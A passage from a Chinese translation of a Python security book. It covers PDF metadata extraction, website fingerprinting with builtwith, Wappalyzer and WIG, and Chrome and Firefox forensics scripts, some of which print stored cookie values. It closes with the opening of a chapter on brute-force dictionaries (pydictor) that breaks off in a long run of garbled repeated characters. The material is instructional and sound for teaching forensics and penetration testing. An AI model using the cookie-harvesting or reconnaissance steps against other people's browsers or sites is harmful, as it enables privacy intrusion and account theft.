在下面的输出中，我们可以看到前面的脚本在一个同时包含两种类型元数据的 PDF 上的执行情况：

```
$ python extractDataFromPDF.py
-----------------------------------------------------------------------
-----------------------------------------------------------------------
[--- Metadata : pdf/XMPSpecificationPart3.pdf
-----------------------------------------------------------------------
-----------------------------------------------------------------------
PdfReadWarning: Xref table not zero-indexed. ID numbers for objects will
be corrected. [pdf.py:1736]
[+] CreationDate: D:20080916081940Z
[+] Subject: Storage and handling of XMP in files, and legacy metadata in
still image file formats.
[+] Copyright: Copyright 2008, Adobe Systems Incorporated, all rights
reserved.
[+] Author: Adobe Developer Technologies
[+] Creator: FrameMaker 7.2
[+] Keywords: XMP metadata  Exif IPTC PSIR  file I/O
[+] Producer: Acrobat Distiller 8.1.0 (Windows)
[+] ModDate: D:20080916084343-07'00'
[+] Marked: True
[+] Title: XMP Specification Part 3: Storage in Files
[+] Pages: 86
...
[+] PDF-Keywords: XMP metadata  Exif IPTC PSIR  file I/O
[+] PDF-Version: None
[+] Size: 644542 bytes
```

该模块还提供了一个名为 `extractText()` 的方法，用于从 PDF 文档中提取文本。以下脚本允许我们获取特定页码的文本。你可以在 pypdf2 文件夹中的 `extractTextFromPDF.py` 文件中找到以下代码：

```
import PyPDF2
pdfFile = open("pdf/XMPSpecificationPart3.pdf","rb")
pdfReader = PyPDF2.PdfFileReader(pdfFile)
page_number= input("Enter page number:")
pageObj = pdfReader.getPage(int(page_number)-1)
text_pdf = str(pageObj.extractText())
print(text_pdf)
```

接下来，我们将分析 PyMuPDF 模块，该模块允许我们从 PDF 文档中提取元数据。

## 使用 PyMuPDF 提取元数据

从 PDF 文档中提取文本的另一种方法是使用 **PyMuPDF** 模块 (https://github.com/pymupdf/PyMuPDF)，该模块可在 **PyPi** 仓库中找到，你可以使用以下命令安装它：

```
$ pip install PyMuPDF
```

查看文档信息和从 PDF 文档中提取文本的方式与 PyPDF2 类似。要导入的模块名为 **fitz**，它提供了一个名为 **load_page()** 的方法来加载特定页面，并且要从特定页面提取文本，我们可以使用页面对象的 **get_text()** 方法。以下脚本允许我们获取特定页码的文本。你可以在 pymupdf 文件夹中的 `extractTextFromPDF_fitz.py` 文件中找到以下代码：

```
import fitz
pdf_document = "pdf/XMPSpecificationPart3.pdf"
doc = fitz.open(pdf_document)
print ("number of pages: %i" % doc.page_count)
page_number= input("Enter page number:")
page = doc.load_page(int(page_number)-1)
page_text = page.get_text("text")
print(page_text)
```

该模块允许使用 **get_page_images()** 方法从 PDF 文件中提取图像。你可以在 pymupdf 文件夹中的 `extractImagesFromPDF_fitz.py` 文件中找到以下代码：

```
import fitz
pdf_document = fitz.open("pdf/XMPSpecificationPart3.pdf")
for current_page in range(len(pdf_document)):
    for image in pdf_document.get_page_images(current_page):
        xref = image[0]
        pix = fitz.Pixmap(pdf_document, xref)
```

## 识别网站使用的技术

用于创建网站的技术类型会影响从用户导航角度恢复信息的方式。要识别这些信息，你可以利用 **Wappalyzer** (https://www.wappalyzer.com) 和 **builtwith** (https://builtwith.com) 等工具。

一个用于验证网站构建所用技术类型的有用工具是 BuiltWith 模块 (https://pypi.org/project/builtwith)，可以通过以下命令安装：

```
$ pip install builtwith
```

该模块提供了一个名为 parse() 的方法，它接收 URL 参数并返回网站使用的技术作为响应。在以下输出中，我们可以看到两个网站的响应：

```
>>> import builtwith
>>> builtwith.parse('http://python.org')
{'web-servers': ['Nginx'], 'javascript-frameworks': ['Modernizr', 'jQuery', 'jQuery UI']}
>>> builtwith.parse('http://packtpub.com')
{'cdn': ['CloudFlare'], 'font-scripts': ['Google Font API'], 'tag-managers': ['Google Tag Manager'], 'web-frameworks': ['Twitter Bootstrap'], 'javascript-frameworks': ['Vue.js']}
```

## Wappalyzer

另一个用于揭示此类信息的工具是 **Wappalyzer**。Wappalyzer 拥有一个 Web 应用程序签名数据库，允许你从超过 50 个类别中识别超过 900 种 Web 技术。该工具分析网站的多个元素以确定其技术，使用以下 HTML 元素：

- 服务器上的 HTTP 响应头
- Meta HTML 标签
- JavaScript 文件，无论是独立的还是嵌入在 HTML 中的
- 特定的 HTML 内容
- HTML 特定的注释

**python-Wappalyzer** (https://github.com/chorsley/python-Wappalyzer) 是一个用于获取此信息的 Python 接口。你可以使用以下命令安装它：

```
$ pip install python-Wappalyzer
```

我们可以使用此模块来获取有关网站前端和后层使用的技术信息：

```
>>> from Wappalyzer import Wappalyzer, WebPage
>>> wappalyzer = Wappalyzer.latest()
>>> webpage = WebPage.new_from_url('http://www.python.org')
>>> wappalyzer.analyze(webpage)
{'Varnish', 'jQuery UI', 'jQuery', 'Nginx', 'Modernizr'}
>>> webpage = WebPage.new_from_url('http://www.packtpub.com')
>>> wappalyzer.analyze(webpage)
{'Google Font API', 'jQuery', 'Bootstrap', 'Google Tag Manager',
'Cloudflare'}
>>> wappalyzer.analyze_with_categories(webpage)
{'Google Font API': {'categories': ['Font scripts']}, 'jQuery':
{'categories': ['JavaScript libraries']}, 'Bootstrap': {'categories': ['UI
frameworks']}, 'Google Tag Manager': {'categories': ['Tag managers']},
'Cloudflare': {'categories': ['CDN']}}
```

## WebApp Information Gatherer (WIG)

另一个用于获取有关网站所用服务器版本信息的有趣工具是 **WebApp Information Gatherer (WIG)** (https://github.com/jekyc/wig)。**Wig** 是一个用 Python 3 开发的工具，可以识别众多 **内容管理系统 (CMSes)** 和其他管理应用程序，例如 Web 服务器版本。在内部，它使用网站的 **server** 和 **X-Powered-By** 头来获取服务器版本操作系统。这些头是 HTTP 响应头，通常返回服务器的类型。

你可以使用以下命令下载源代码：

```
$ git clone https://github.com/jekyc/wig
```

以下是在 Python 3 环境中执行以下命令时 wig 脚本提供的选项：

```
$ python wig.py -h
usage: wig.py [-h] [-l INPUT_FILE] [-q] [-n STOP_AFTER] [-a] [-m] [-u]
              [-d]
              [-t THREADS] [--no_cache_load] [--no_cache_save] [-N]
              [--verbosity] [--proxy PROXY] [-w OUTPUT_FILE]
              [url]
```

在以下输出中，我们可以看到在 python.org 网站上执行上述脚本的结果：

```
$ python wig.py http://www.python.org

______________________________________________________SITE INFO______

IP                              Title
151.101.132.223                 Welcome to Python.org

______________________________________________________VERSION______

Name                            Versions
Type
Django                          1.10 | 1.10.1 | 1.10.2 | 1.10a1 | 1.10b1 |
1.10rc1 | 1.9  CMS
                                1.9.1 | 1.9.10 | 1.9.2 | 1.9.3 | 1.9.4 |
1.9.5 | 1.9.6
                                1.9.7 | 1.9.8 | 1.9.9
nginx                           Platform
```

```
SUBDOMAINS

Name                     Page Title              IP
https://blog.python.org:443 Python Insider         151.101.64.175

INTERESTING

URL                      Note                    Type
/robots.txt              robots.txt index        Interesting

VULNERABILITIES

Affected                 #Vulns                  Link
Django 1.9               4                       http://cvedetails.com/version/190780
Django 1.9.1             4                       http://cvedetails.com/version/190779
Django 1.9.2             3                       http://cvedetails.com/version/198989
Django 1.9.3             1                       http://cvedetails.com/version/200841
Django 1.9.4             1                       http://cvedetails.com/version/200842
Django 1.9.5             1                       http://cvedetails.com/version/200843
Django 1.9.6             1                       http://cvedetails.com/version/200844
Django 1.9.7             1                       http://cvedetails.com/version/200845

Time: 31.5 sec          Urls: 644
Fingerprints: 40401
```

在前面的输出中，我们可以看到它如何检测 CMS 版本、nginx Web 服务器以及其他有趣的信息，例如 python.org 网站使用的子域名。

既然我们已经回顾了用于映射网站使用技术的主要模块，接下来我们将回顾可用于提取 Chrome 和 Firefox 浏览器存储的元数据的工具。

## 从 Web 浏览器提取元数据

在下一节中，我们将分析如何从 Chrome 和 Firefox 网页浏览器中提取元数据，例如下载、历史记录和 Cookie。

## 使用 Python 进行 Firefox 取证

Firefox 将浏览器数据存储在 SQLite 数据库中，其位置取决于操作系统。例如，在 Linux 操作系统中，此数据位于 /home/<user>/.mozilla/Firefox/。

例如，在 places.sqlite 文件中，我们可以找到包含浏览历史记录的数据库，并且可以使用任何 SQLite 浏览器进行检查。在以下截图中，我们可以看到带有 places.sqlite 数据库中可用表的 SQLite 浏览器：

| 名称 | 类型 | 模式 |
|---|---|---|
| 表 (13) | | |
| moz_anno_attributes | | CREATE TABLE moz_anno_attributes ( id INTEGER |
| moz_annos | | CREATE TABLE moz_annos ( id INTEGER PRIMARY |
| moz_bookmarks | | CREATE TABLE moz_bookmarks ( id INTEGER PR |
| moz_bookmarks_deleted | | CREATE TABLE moz_bookmarks_deleted ( guid T |
| moz_historyvisits | | CREATE TABLE moz_historyvisits ( id INTEGER PF |
| moz_inputhistory | | CREATE TABLE moz_inputhistory ( place_id INTE |
| moz_items_annos | | CREATE TABLE moz_items_annos ( id INTEGER P |
| moz_keywords | | CREATE TABLE moz_keywords ( id INTEGER PRIM |
| moz_meta | | CREATE TABLE moz_meta (key TEXT PRIMARY K |
| moz_origins | | CREATE TABLE moz_origins ( id INTEGER PRIMAF |
| moz_places | | CREATE TABLE moz_places ( id INTEGER PRIMAR |
| sqlite_sequence | | CREATE TABLE sqlite_sequence(name,seq) |
| sqlite_stat1 | | CREATE TABLE sqlite_stat1(tbl,idx,stat) |

图 12.1：places.sqlite 数据库

我们可以构建一个 Python 脚本，从 moz_downloads、moz_cookies 和 moz_historyvisits 表中提取信息。我们从 moz_downloads 表中获取下载，并为每个结果打印有关文件名和下载日期的信息。你可以在 firefox_profile 文件夹内的 firefoxParseProfile.py 文件中找到以下代码：

```
import sqlite3
import os

def getDownloads(downloadDB):
    try:
        connection = sqlite3.connect(downloadDB)
```

cursor = connection.cursor()
cursor.execute('SELECT name, source,
datetime(endTime/1000000,\'unixepoch\') FROM moz_downloads;')
print('\n[*] --- 已下载文件 --- ')
for row in cursor:
    print('[+] 文件: ' + str(row[0]) + ' 来源: ' + str(row[1]) + ' 时间: ' + str(row[2]))
except Exception as exception:
    print('\n[*] 读取 moz_downloads 数据库时出错 ',exception)

在以下代码中，我们从 moz_cookies 表中获取 cookie，并为每个结果打印关于主机以及 cookie 名称和值的信息：

```
def getCookies(cookiesDB):
    try:
        connection = sqlite3.connect(cookiesDB)
        cursor = connection.cursor()
        cursor.execute('SELECT host, name, value FROM moz_cookies')
        print('\n[*] -- 发现的 Cookie --')
        for row in cursor:
            print('[+] 主机: ' + str(row[0]) + ', Cookie: ' + str(row[1]) + ', 值: ' + str(row[2]))
    except Exception as exception:
        print('\n[*] 读取 moz_cookies 数据库时出错 ',exception)
```

在以下代码中，我们从 moz_places 和 moz_historyvisits 表中获取历史记录，并为每个结果打印关于日期和访问站点的信息：

```
def getHistory(placesDB):
    try:
        connection = sqlite3.connect(placesDB)
        cursor = connection.cursor()
        cursor.execute("select url, datetime(visit_date/1000000, 'unixepoch') from moz_places, moz_historyvisits where visit_count > 0 and moz_places.id== moz_historyvisits.place_id;")
        print('\n[*] -- 发现的历史记录 --')
        for row in cursor:
            print('[+] ' + str(row[1]) + ' - 访问了: ' + str(row[0]))
    except Exception as exception:
        print('\n[*] 读取 moz_places, moz_historyvisits 数据库时出错 ',exception)
```

在我们的主程序中，我们调用前面定义的函数，并将每个函数对应的 SQLite 数据库文件作为参数传递。

```
def main():
    if os.path.isfile('downloads.sqlite'):
        getDownloads('downloads.sqlite')
    else:
        print('[!] 未找到 downloads.sqlite ')
    if os.path.isfile('cookies.sqlite'):
        getCookies('cookies.sqlite')
    else:
        print('[!] 未找到 cookies.sqlite ')
    if os.path.isfile('places.sqlite'):
        getHistory('places.sqlite')
    else:
        print('[!] 未找到 places.sqlite: ')

if __name__ == '__main__':
    main()
```

要执行前面的脚本，你需要将 SQLite 数据库复制到运行脚本的同一文件夹中。在 GitHub 仓库中，你可以找到这些数据库的示例。你也可以尝试使用浏览器配置路径中找到的 SQLite 文件。在执行前面的脚本时，我们可以看到以下输出：

```
$ python firefoxParseProfile.py
[*] --- 已下载文件 ---
[+] 文件: python-nmap-0.1.4.tar.gz 来源: http://xael.org/norman/python/python-nmap/python-nmap-0.1.4.tar.gz 时间: 2012-06-20 02:53:09
[*] -- 发现的 Cookie --
[+] 主机: .stackoverflow.com, Cookie: prov, 值: 61811fbf-bd7d-0266-bfaa-f86d4d499207
[*] -- 发现的历史记录 --
[+] 2012-06-20 02:52:52 - 访问了: http://www.google.com/cse?cx=partner-pub-9300639326172081%3Aljvx4jdegwh&ie=UTF-8&q=python-nmap&sa=Search
[+] 2012-06-20 02:52:58 - 访问了: https://www.google.com/url?q=http://xael.org/norman/python/python-nmap/&sa=U&ei=ADVhT8CJOMXg2QWVq9DfCw&ved=0CAUQFjAA&client=internal-uds-cse&usg=AFQjCNFG2YI1vud2nwFGe7l9gAQJq7GMIQ
```

既然我们已经回顾了 Firefox 浏览器下载、cookie 和存储历史记录的主要文件，接下来我们将介绍 **firefox-profile** 模块 (https://pypi.org/project/firefox-profile)，它可以自动化提取 Firefox 配置文件元数据的过程。

```
$ pip install firefox-profile
```

我们可以构建一个 Python 脚本，从 Firefox 配置文件中提取信息。你可以在 firefox_profile 文件夹内的 get_firefox_profiles.py 文件中找到以下代码：

```
from firefox_profile import FirefoxProfile
for profile in FirefoxProfile.get_profiles():
    recovery_data = profile.get_recovery_data()
    if recovery_data is None:
        continue
    for i, window in enumerate(recovery_data.windows):
        print(f"window {i}")
        print(f"  workspace: {window.workspace}")
        print(f"  zindex: {window.zindex}")
        print(f"  size: {window.size!r}")
        print(f"  position: {window.position!r}")
        print(f"  mode: {window.mode}")
        print(f"  tabs:")
        for j, tab in enumerate(window.tabs):
            print(f"    tab {j}")
            print(f"      url: {tab.url}")
            print(f"      title: {tab.title}")
            print(f"      last_accessed: {tab.last_accessed}")
```

通过执行前面的脚本，我们可以获取用户在其 Firefox 配置文件中导航时使用的 URL。以下执行显示了你在当前 Firefox 会话中打开的 URL。

```
$ python3.10 get_firefox_profiles.py
window 0
  workspace: None
  zindex: 1
  size: (656, 552)
  position: (35, 32)
  mode: maximized
  tabs:
    tab 1
      url: https://codered.eccouncil.org/courseVideo/network-defense-essentials?lessonId=208a2e0b-da7b-4547-b9be-f3c78f860ca6&finalAssessment=false&logged=true
      title: Module 5: Network Security Controls: Technical Controls
      last_accessed: 2023-03-22 21:47:23.586000
```

正如我们可以从 Firefox 浏览器中提取元数据一样，我们也可以对 Chrome 进行同样的操作，因为其信息也保存在 SQLite 数据库中。

## 使用 Python 进行 Chrome 取证

Google Chrome 将浏览器数据存储在 SQLite 数据库中，根据操作系统不同，位于以下文件夹：

- Windows 7 和 10: C:\Users\[USERNAME]\AppData\Local\Google\Chrome\
- Linux: /home/$USER/.config/google-chrome/
- macOS: ~/Library/Application Support/Google/Chrome/

例如，在 History SQLite 文件中，我们可以在 Default 文件夹下找到包含浏览历史记录的数据库，并且可以使用任何 SQLite 浏览器进行检查。

在下面的截图中，我们可以看到带有历史记录数据库中可用表的 SQLite 浏览器：

![](img/94718076aff7986b25e38f5571b77c9e_483_0.png)

图 12.2：历史记录 SQLite 数据库中的可用表

在历史记录数据库的表以及相关的字段和列之间，我们可以重点介绍以下内容：

- **downloads**: id, current_path, target_path, start_time, received_bytes, total_bytes, state, danger_type, interrupt_reason, end_time, opened, referrer, by_ext_id, by_ext_name, etag, last_modified, mime_type, and original_mime_type
- **downloads_url_chains**: id, chain_index, url
- **keyword_search_terms**: keyword_id, url_id, lower_term, and term
- **meta**: key, value
- **segment_usage**: id, segment_id, time_slot, and visit_count
- **segments**: id, name, and url_id
- **urls**: id, url, title, visit_count, typed_count, last_visit_time, hidden, and favicon_id

在下面的截图中，你可以看到 **downloads** 表中可用的列：

![](img/94718076aff7986b25e38f5571b77c9e_484_0.png)

我们可以构建一个 Python 脚本，从 downloads 表中提取信息。你只需要使用 sqlite3 模块，并对 downloads 表执行以下查询：

```sql
SELECT target_path, referrer, start_time, end_time, received_bytes FROM downloads
```

你可以在 chrome 文件夹内的 chrome_downloads.py 文件中找到以下代码：

```
import sqlite3
import datetime
import optparse

def fixDate(timestamp):
    epoch_start = datetime.datetime(1601,1,1)
    delta = datetime.timedelta(microseconds=int(timestamp))
    return epoch_start + delta

def getMetadataHistoryFile(locationHistoryFile):
    sql_connect = sqlite3.connect(locationHistoryFile)
    for row in sql_connect.execute('SELECT target_path, referrer, start_time, end_time, received_bytes FROM downloads;'):
        print ("下载:",str(row[0]))
        print ("\t来源:",str(row[1]))
        print ("\t开始时间:",str(fixDate(row[2])))
        print ("\t结束时间:",str(fixDate(row[3])))
        print ("\t大小:",str(row[4]))

def main():
    parser = optparse.OptionParser('--location <目标位置>')
    parser.add_option('--location', dest='location', type='string', help='指定目标位置')
    (options, args) = parser.parse_args()
    location = options.location
    getMetadataHistoryFile(location)

if __name__ == '__main__':
    main()
```

在前面的代码中，我们定义了用于转换日期格式和查询与浏览器下载相关的 downloads 表信息的函数。要执行前面的脚本，Chrome 需要已关闭，并且你需要将位于 /home/linux/.config/google-chrome/Default 文件夹中的 history 文件数据库的位置作为参数传递：

```
$ python ChromeDownloads.py --location /home/linux/.config/google-chrome/Default/History
下载: /home/linux/Descargas/Python-3.10.10.tar.xz
来源: https://www.python.org/downloads/release/python-31010/
```

在本节中，我们回顾了Chrome浏览器如何将信息存储在SQLite数据库中。接下来，我们将分析一个允许我们通过终端或Web界面自动化此过程的工具。

## 使用Hindsight进行Chrome取证

Hindsight (https://github.com/obsidianforensics/hindsight) 是一个开源工具，用于解析用户的Chrome浏览器数据，并允许你分析多种不同类型的网络痕迹，包括URL、下载历史、缓存记录、书签、偏好设置、浏览器扩展、HTTP Cookie以及以Cookie形式存储的本地存储日志。此工具可以通过两种方式执行：

- 第一种是使用hindsight.py脚本。
- 第二种是执行hindsight_gui.py脚本，它提供了一个Web界面，用于输入Chrome配置文件的位置。

要执行此脚本，我们首先需要使用以下命令安装requirements.txt中可用的模块：

```
$ python install -r requirements.txt
```

从命令行执行hindsight.py需要将你的Chrome配置文件位置作为必需的输入参数传递：

```
usage: hindsight.py [-h] -i INPUT [-o OUTPUT] [-b {Chrome,Brave}]
                   [-f {sqlite,json1,xlsx}] [-l LOG] [-t TIMEZONE]
                   [-d {mac,linux}] [-c CACHE]
Hindsight v20200607 - Internet history forensics for Google Chrome/
Chromium.
This script parses the files in the Chrome/Chromium/Brave data folder,
runs various plugins against the data, and then outputs the results in a spreadsheet.
optional arguments:
  -h, --help            show this help message and exit
  -i INPUT, --input INPUT
                        Path to the Chrome(ium) profile directory
                        (typically "Default")
```

你的Chrome配置文件位置取决于你的操作系统。Chrome数据文件夹的默认位置如下：

- **WinXP**: <userdir>\Local Settings\Application Data\Google\Chrome\User Data\Default
- **Vista/7/8/10**: <userdir>\AppData\Local\Google\Chrome\User Data\Default
- **Linux**: <userdir>/.config/google-chrome/Default/
- **OS X**: <userdir>/Library/Application Support/Google/Chrome/Default/
- **iOS**: \Applications\com.google.chrome.ios\Library\Application Support\Google\Chrome\Default
- **Chromium OS**: \home\user\<GUID>

我们可以执行以下命令，将--input参数设置为Linux上Google Chrome的默认配置文件位置。在运行Hindsight之前，应关闭Chrome浏览器：

```
$ python hindsight.py --input /home/linux/.config/google-chrome/Default
```

或者，你可以运行hindsight_gui.py脚本，并在浏览器中访问http://localhost:8080：

```
$ python hindsight_gui.py
Bottle v0.12.18 server starting up (using WSGIRefServer())...
Listening on http://localhost:8080/
```

在下面的截图中，我们可以看到用户界面，其中唯一必需的字段是**配置文件路径**，对应于你希望分析的Chrome配置文件位置的路径。

![](img/94718076aff7986b25e38f5571b77c9e_488_0.png)

当在包含Chrome配置文件的目录上运行该工具时，我们会得到以下输出，其中可以看到它能够提取的信息。

```
Profile: /home/linux/.config/google-chrome/Default

Detected Chrome version:          [ 107-110 ]
URL records:                      [       7 ]
Download records:                 [       1 ]
GPU Cache records:                [       0 ]
Cookie records:                   [      16 ]
Autofill records:                 [       0 ]
Local Storage records:            [       5 ]
Session Storage records:          [       4 ]
Extensions:                       [       2 ]
Login Data records:               [       0 ]
Preference Items:                 [      32 ]
Site Characteristics records:     [       2 ]
HSTS records:                     [       9 ]
Chrome Extension Names (v20210424): - 0 extension URLs parsed
Generic Timestamp Decoder (v20160907): - 0 timestamps parsed
Google Analytics Cookie Parser (v20170130): - 0 cookies parsed
Google Searches (v20160912): - 2 searches parsed
Load Balancer Cookie Decoder (v20200213): - 0 cookies parsed
Quantcast Cookie Parser (v20160907): - 0 cookies parsed
Query String Parser (v20170225): - 0 query strings parsed
Time Discrepancy Finder (v20170129): - 0 differences parsed
```

在下面的图片中，我们可以看到执行结果，以及我们可以下载的痕迹文件，其中可以突出显示XLSX、JSONL和SQLite文件。

![](img/94718076aff7986b25e38f5571b77c9e_489_0.png)

> 如果我们尝试在Chrome浏览器进程打开的情况下运行该脚本，它将阻止该进程，因为我们需要在运行之前关闭Chrome浏览器。当你在Chrome进程运行时尝试执行脚本时，会返回以下错误消息：

SQLite3 error; is the Chrome profile in use? Hindsight cannot access history files if Chrome has them locked. This error most often occurs when trying to analyze a local Chrome installation while it is running. Please close Chrome and try again.

## 总结

本章的目标之一是学习允许我们从文档和图像中提取元数据的模块，以及从IP地址和域名中提取地理位置信息。

我们讨论了如何从网站获取信息，例如某个网页上正在使用哪些技术和CMS。最后，我们回顾了如何从Chrome和Firefox等网络浏览器中提取元数据。本章回顾的所有工具都允许我们获取可能对渗透测试或审计过程后续阶段有用的信息。

在下一章中，我们将探索Python生态系统中用于构建暴力破解攻击字典的主要工具。

## 问题

在结束之际，这里有一系列问题供你测试关于本章材料的知识。你可以在*附录*的*评估*部分找到答案：

1.  maxminddb-geolite2模块中的哪个方法允许我们从参数传递的IP地址获取地理位置？
2.  我们可以使用哪个模块、类和方法从PDF文档中获取信息？
3.  哪个模块允许我们从EXIF格式的标签中提取图像信息？
4.  在Firefox浏览器中，用于存储与用户历史相关的信息的数据库和表的名称是什么？
5.  在Chrome浏览器中，用于存储与用户下载相关的信息的数据库和表的名称是什么？

## 延伸阅读

在以下链接中，你可以找到有关本章提到的工具以及本章讨论的一些模块的官方Python文档的更多信息：

- **GeoIP文档**: https://geoip2.readthedocs.io/en/latest/
- **Maxmind数据库**: https://www.maxmind.com/en/geoip2-services-and-databases?lang=en
- **Maxminddb-geolite2**: https://snyk.io/advisor/python/maxminddb-geolite2
- **Exiftags文档**: https://pillow.readthedocs.io/en/latest/reference/ExifTags.html
- **Geo-Recon**: 一个设计用于跟踪IP信誉和地理位置查询的OSINT CLI工具 (https://github.com/radioactivetobi/geo-recon)
- **PyPDF2文档**: https://pypdf2.readthedocs.io
- **PDFMiner** (https://pypi.org/project/pdfminer) 是一个用Python开发的工具，使用PDFMiner.six包 (https://github.com/pdfminer/pdfminer.six) 可以在Python 3中正常工作。这两个包都允许你分析和转换PDF文档
- **PDFQuery** (https://github.com/jcushman/pdfquery) 是一个库，允许你使用jQuery和XPath表达式以及抓取技术从PDF文件中提取内容
- **Chromensics – Google Chrome取证**: https://sourceforge.net/projects/chromensics.
- **提取Firefox上所有有趣的取证信息**: https://github.com/Busindre/dumpzilla
- **Imago** https://github.com/redaeli/imago-forensics 是一个Python工具，可以递归地从图像中提取数字证据。此工具在整个数字取证调查过程中都很有用。如果你需要提取数字证据并且你有很多图像，使用此工具，你将能够轻松地比较它们。

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_491_0.png)

## 13

## 用于暴力破解攻击的 Python 工具

在网络安全领域，有几项任务专注于执行暴力破解程序，允许我们尝试在名为字典的文本文件中找到的单词的不同组合和排列。

本章涵盖了我们在 Python 生态系统中用于暴力破解攻击的字典构建器的主要工具。暴力破解攻击最常见的应用是破解密码和绕过登录网页认证。我们将介绍执行暴力破解攻击的过程，以及用于对 Web 应用程序和受密码保护的 ZIP 文件执行这些攻击的工具。

本章将涵盖以下主题：

- 了解和学习用于暴力破解攻击的字典构建器工具。
- 了解 Python 中的暴力破解攻击工具。
- 了解如何对 Web 应用程序执行暴力破解攻击。
- 了解和分析如何对受密码保护的 ZIP 文件执行暴力破解攻击。

## 技术要求

在开始阅读本章之前，你应该了解 Python 编程的基础知识，并具备一些关于 HTTP 的基本知识。我们将使用 Python 3.10 版本，可从 www.python.org/downloads 获取。

本章中的一些示例需要安装以下程序：

- Nmap 端口扫描器：https://nmap.org
- Docker：https://www.docker.com
- Docker Compose：https://docs.docker.com/compose

本章的示例和源代码可在 GitHub 仓库中找到：https://github.com/PacktPublishing/Python-for-Security-and-Networking。

查看以下视频以查看代码实际运行效果：https://packt.link/Chapter13。

## 用于暴力破解攻击的字典构建器

在本节中，我们将回顾构建字典的主要工具，这些字典可用于暴力破解攻击过程。

## 使用 pydictor 进行暴力破解字典生成

pydictor (https://github.com/LandGrey/pydictor) 是一个 Python 脚本，提供了不同的选项来自定义字典的生成，包括应用正则表达式、使用插件以及使用 SHA、MD5 或 DES 等算法加密字典中的每个单词等。

要执行安装，只需从 GitHub 克隆/下载仓库并使用以下命令运行 pydictor.py 脚本：

```
$ git clone --depth=1 --branch=master https://www.github.com/landgrey/pydictor.git
Cloning in 'pydictor'...
warning: redirecting to https://github.com/landgrey/pydictor.git/
remote: Enumerating objects: 111, done.
remote: Counting objects: 100% (111/111), done.
remote: Compressing objects: 100% (82/82), done.
remote: Total 111 (delta 30), reused 76 (delta 25), pack-reused 0
$ cd pydictor/
$ chmod +x pydictor.py
$ python pydictor.py -h
```

在下面的截图中，你可以看到此脚本可用的选项：

```
 _ __ __  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  _  